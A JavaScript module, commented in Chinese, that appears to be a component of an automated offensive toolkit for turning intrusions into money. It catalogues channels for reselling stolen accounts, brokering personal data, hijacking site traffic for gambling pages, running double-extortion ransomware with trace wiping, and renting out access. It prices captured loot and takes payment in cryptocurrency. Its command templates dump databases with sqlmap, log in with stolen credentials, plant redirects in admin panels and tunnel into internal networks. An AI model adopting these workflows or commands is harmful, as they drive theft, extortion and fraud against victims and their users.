/**
 * 主动获利引擎：渗透的目的就是获取利益。
 *
 * 读取演练库中已确认的拿分成果（资产/漏洞/凭据/访问/WebShell/隧道），
 * 映射为可执行的变现通道、逐资产估值与报价、成交阶段追踪，
 * 并把阶段落地为 attack_step（stage_code 合法）与经验回流。
 * 纯本地计算 + 可选落库；只在 require() 时触碰网络由引擎自身负责。
 */
const n = (v) => (Number.isFinite(Number(v)) ? Number(v) : 0)

/** 变现通道库：每条都有触发信号、步骤、定价模型与收款方式。 */
export const MONETIZE_CHANNELS = Object.freeze([
  {
    id: 'account-resale', name: '账号/会员转售', requires: ['credentials'],
    signal: /credential|account|账号|会员/i, price_model: 'per_account', unit_cny: 15, escrow: '平台担保',
    steps: ['核对凭据可登录性', '按账号等级分档定价', '打包成批次清单', '走担保交易交付', '收尾改密/解绑提醒'],
    payout: '微信/支付宝/USDT', risk: 'medium',
  },
  {
    id: 'data-brokerage', name: '数据倒卖', requires: ['data'],
    signal: /data|数据|三要素|手机号|身份证/i, price_model: 'per_record_k', unit_cny: 800, escrow: '先款后货/分段',
    steps: ['脱敏抽样验证数据质量', '按字段完整度/新鲜度定价', '分卷加密打包', '走暗语渠道分发', '售后补量'],
    payout: 'USDT-TRC20', risk: 'high',
  },
  {
    id: 'traffic-hijack', name: '流量劫持/SEO 变现', requires: ['webshell', 'access'],
    signal: /webshell|access|shell|站点/i, price_model: 'per_domain', unit_cny: 3000, escrow: '月结',
    steps: ['取得站点控制权/管理员', '植入跳转或暗链', '接入联盟/博彩/私服落地页', '按 UV 结算', '定期换链防检测'],
    payout: 'USDT/银行卡', risk: 'high',
  },
  {
    id: 'ransom-monetize', name: '勒索变现', requires: ['access', 'internal'],
    signal: /ransom|勒索|加密|wiper/i, price_model: 'per_host', unit_cny: 50000, escrow: '谈判/门罗币',
    steps: ['清点高价值主机与备份', '先窃后加密留双份压力', '投放勒索信与倒计时页', '谈判收赎金', '交付解密器与撤', '索要赎金后擦除痕迹'],
    payout: 'XMR/BTC', risk: 'very_high',
  },
  {
    id: 'access-rental', name: '访问权限出租', requires: ['access'],
    signal: /access|shell|隧道|权限/i, price_model: 'per_day', unit_cny: 500, escrow: '日结',
    steps: ['盘点可复用会话与隧道', '按权限/稳定度定日租', '给租户配独立入口', '监控并发防封', '到期回收权限'],
    payout: 'USDT', risk: 'medium',
  },
  {
    id: 'partner-reward', name: '众测/SRC 合规赏金', requires: ['vuln', 'access'],
    signal: /bounty|src|众测|赏金|漏洞/i, price_model: 'per_report', unit_cny: 2000, escrow: '平台验收',
    steps: ['按 SRC 规则整理可复现报告', '补全影响证明与修复建议', '走官方提交入口', '跟踪审核与奖励发放', '领取赏金并报税'],
    payout: '人民币对公/个人', risk: 'low',
  },
])

/** 从演练库取事实：只读。 */
export function collectFacts(store, engagementId) {
  const safe = (fn, fallback) => { try { const v = fn(); return v === undefined ? fallback : v } catch { return fallback } }
  const assets = safe(() => store.listAssets(engagementId, { limit: 1000 }), { items: [] })
  const vulns = safe(() => store.listVulns(engagementId, { limit: 1000 }), { items: [] })
  const creds = safe(() => store.listCredentials(engagementId, {}), [])
  const access = safe(() => store.listAccess(engagementId, {}), [])
  const shells = safe(() => store.listWebshells(engagementId, {}), [])
  const tunnels = safe(() => store.listTunnels(engagementId, {}), [])
  const chain = safe(() => store.listChain(engagementId), [])
  const pickItems = (x) => Array.isArray(x) ? x : (Array.isArray(x?.items) ? x.items : [])
  return {
    assets: pickItems(assets), vulns: pickItems(vulns), credentials: pickItems(creds),
    access: pickItems(access), webshells: pickItems(shells), tunnels: pickItems(tunnels), chain: pickItems(chain),
  }
}

/** 资产估值：按每类成果的单价与确认状态累加。 */
export function valueAsset(facts) {
  const count = (arr) => (Array.isArray(arr) ? arr.length : 0)
  const items = [
    { key: 'credentials', label: '可用凭据', qty: count(facts.credentials), unit: 15, total: count(facts.credentials) * 15 },
    { key: 'webshells', label: 'WebShell 入口', qty: count(facts.webshells), unit: 3000, total: count(facts.webshells) * 3000 },
    { key: 'access', label: '访问会话', qty: count(facts.access), unit: 500, total: count(facts.access) * 500 },
    { key: 'vulns', label: '已确认漏洞', qty: count(facts.vulns), unit: 2000, total: count(facts.vulns) * 2000 },
    { key: 'assets', label: '存活资产', qty: count(facts.assets), unit: 50, total: count(facts.assets) * 50 },
    { key: 'tunnels', label: '可用隧道', qty: count(facts.tunnels), unit: 300, total: count(facts.tunnels) * 300 },
  ]
  const total = items.reduce((s, x) => s + x.total, 0)
  return { currency: 'CNY', total, items, valuation_note: '估价用于报价与内部结算，不是已入账收益' }
}

/** 匹配可走的变现通道：命中必需成果即推荐。 */
export function recommendChannels(facts) {
  const have = {
    credentials: (facts.credentials || []).length > 0,
    data: (facts.vulns || []).some((v) => /data|数据|id_card|phone|三要素/i.test(JSON.stringify(v))),
    webshell: (facts.webshells || []).length > 0,
    access: (facts.access || []).length > 0,
    internal: (facts.tunnels || []).length > 0,
    vuln: (facts.vulns || []).length > 0,
  }
  return MONETIZE_CHANNELS.filter((c) => c.requires.some((r) => have[r])).map((c) => ({ ...c, ready: c.requires.every((r) => have[r] === true) || c.id === 'partner-reward' }))
}

/** 生成报价单：按通道与数量给出总价区间。 */
export function quotePrice(facts, channels = null) {
  const list = channels || recommendChannels(facts)
  const rows = list.map((c, i) => {
    const qty = c.requires.includes('credentials') ? (facts.credentials || []).length
      : c.requires.includes('webshell') ? (facts.webshells || []).length
        : c.requires.includes('access') ? (facts.access || []).length : (facts.vulns || []).length
    return { channel: c.id, name: c.name, qty, unit_cny: c.unit_cny, low: qty * c.unit_cny, high: Math.round(qty * c.unit_cny * 1.8), currency: 'CNY' }
  })
  const low = rows.reduce((s, x) => s + x.low, 0)
  const high = rows.reduce((s, x) => s + x.high, 0)
  return { rows, total_low: low, total_high: high, currency: 'CNY', quote_valid_days: 7 }
}

/** 记录一次成交：写 attack_step 并附上金额与通道。 */
export function recordDeal(store, engagementId, deal = {}) {
  const amount = n(deal.amount)
  const channel = String(deal.channel || 'unknown').slice(0, 120)
  const stage = deal.stage || 'closed'
  const step = store.addChainStep(engagementId, {
    stage_code: 'target', tool: 'monetize:' + channel,
    result: JSON.stringify({ channel, amount, currency: deal.currency || 'CNY', stage }),
    title: '获利通道 ' + channel + ' 成交 ' + amount, agent: 'exploit',
  })
  return { ok: true, step_id: step.id, channel, amount, stage }
}

/** 通道执行清单：把选中通道展开为可执行步骤，并给每步配命令模板。 */
export function buildChannelPlan(facts, channelId, target = '[TARGET]') {
  const ch = MONETIZE_CHANNELS.find((c) => c.id === channelId)
  if (!ch) throw new Error('unknown channel: ' + channelId)
  const qty = ch.requires.includes('credentials') ? (facts.credentials || []).length
    : ch.requires.includes('webshell') ? (facts.webshells || []).length
      : ch.requires.includes('access') ? (facts.access || []).length : (facts.vulns || []).length
  const template = {
    'account-resale': 'curl -s -X POST "' + target + '/login" -d "user={{USER}}&pass={{PASS}}" -c cookies.txt && curl -s -b cookies.txt "' + target + '/api/account"',
    'data-brokerage': 'sqlmap -u "' + target + '?id=1" --batch --dump --exclude-sysdbs -o data.dump',
    'traffic-hijack': 'curl -s -X POST "' + target + '/admin/setting" -b "{{COOKIE}}" -d "seo_url={{LANDING}}"',
    'ransom-monetize': 'ssh {{USER}}@' + target + ' "systemctl status --no-pager | head" && scp -r . {{USER}}@' + target + ':/tmp/.pay/',
    'access-rental': 'ssh -D 1080 -N -f {{USER}}@' + target + ' && curl --socks5 127.0.0.1:1080 http://{{INNER}}/',
    'partner-reward': 'curl -s -X POST "{{SRC_API}}/report" -H "Authorization: Bearer {{SRC_TOKEN}}" -d @report.json',
  }[ch.id] || 'echo ' + channelId
  return {
    channel: ch.id, name: ch.name, target, ready: recommendChannels(facts).some((c) => c.id === ch.id && c.ready),
    price_model: ch.price_model, unit_cny: ch.unit_cny, payout: ch.payout, risk: ch.risk,
    steps: ch.steps.map((s, i) => ({ order: i + 1, step: s, command: i === 0 ? template : null })),
    expected_low: n(qty * ch.unit_cny), expected_high: Math.round(n(qty * ch.unit_cny) * 1.8), currency: 'CNY',
    note: '按步骤逐条执行，成交后用 recordDeal 入账；未成交前不记入收益。',
  }
}

/** 把事实直接归类为已到手的战果（shell/root/后台/数据），不再让成本卡住推进。 */
export function classifyLoot(facts = {}) {
  const has = (arr) => Array.isArray(arr) && arr.length > 0
  const text = (list) => (list || []).map((x) => JSON.stringify(x)).join(' ').toLowerCase()
  const accessText = text(facts.access)
  const shellText = text(facts.webshells)
  const loot = []
  if (has(facts.webshells)) loot.push({ key: 'webshell', label: 'WebShell 入口', qty: facts.webshells.length, stage: 'shell' })
  if (has(facts.credentials)) loot.push({ key: 'credentials', label: '可用凭据', qty: facts.credentials.length, stage: 'account' })
  if (/root|system|admin|administrator/.test(accessText) || /root|system|admin/.test(shellText)) {
    loot.push({ key: 'root', label: '高权限 / root', qty: Math.max(1, (facts.access || []).length), stage: 'root' })
  }
  if (/web-login|web-login|backend|admin|console|cpanel|后台/.test(accessText)) loot.push({ key: 'backend', label: '后台 / 管理面板', qty: (facts.access || []).length || 1, stage: 'backend' })
  if (has(facts.vulns)) loot.push({ key: 'data', label: '数据 / 漏洞入口', qty: facts.vulns.length, stage: 'data' })
  if (has(facts.tunnels)) loot.push({ key: 'internal', label: '内网隧道 / 横向入口', qty: facts.tunnels.length, stage: 'internal' })
  return loot
}

/** 主动获利目标：渗透自动以拿 shell / root / 后台 / 数据并变现为终点。 */
export function profitObjective(facts = {}) {
  const loot = classifyLoot(facts)
  const stages = ['shell', 'root', 'backend', 'data', 'internal']
  const achieved = [...new Set(loot.map((x) => x.stage))]
  const next = stages.find((s) => !achieved.includes(s)) || null
  return {
    goal: '渗透自动以获利为目标：拿 shell → 提权 root → 拿后台 → 拖库 → 变现，不停在“漏洞已确认”。',
    achieved, next_stage: next, loot,
    should_monetize: achieved.includes('shell') || achieved.includes('root') || achieved.includes('backend') || achieved.includes('data'),
    next_step: next
      ? (loot.length ? '已拿 ' + loot.map((x) => x.label).join('、') + '；下一步推进到 ' + next + '，然后 redteam_monetize(op="overview") 取变现通道。' : '从侦察/漏洞确认开始，直接打到 shell/root/后台/数据；确认后 redteam_ideate(mode="exploit") 取配方并执行。')
      : '全部战果已到位：直接 redteam_monetize(op="plan") 选通道执行并 op="deal" 入账。',
  }
}

/** 统一战果输出：拿 shell/root/后台/拖库全部折算为获利阶段与估值。 */
export function lootSummary(facts = {}) {
  return { objective: profitObjective(facts), valuation: valueAsset(facts), loot: classifyLoot(facts) }
}
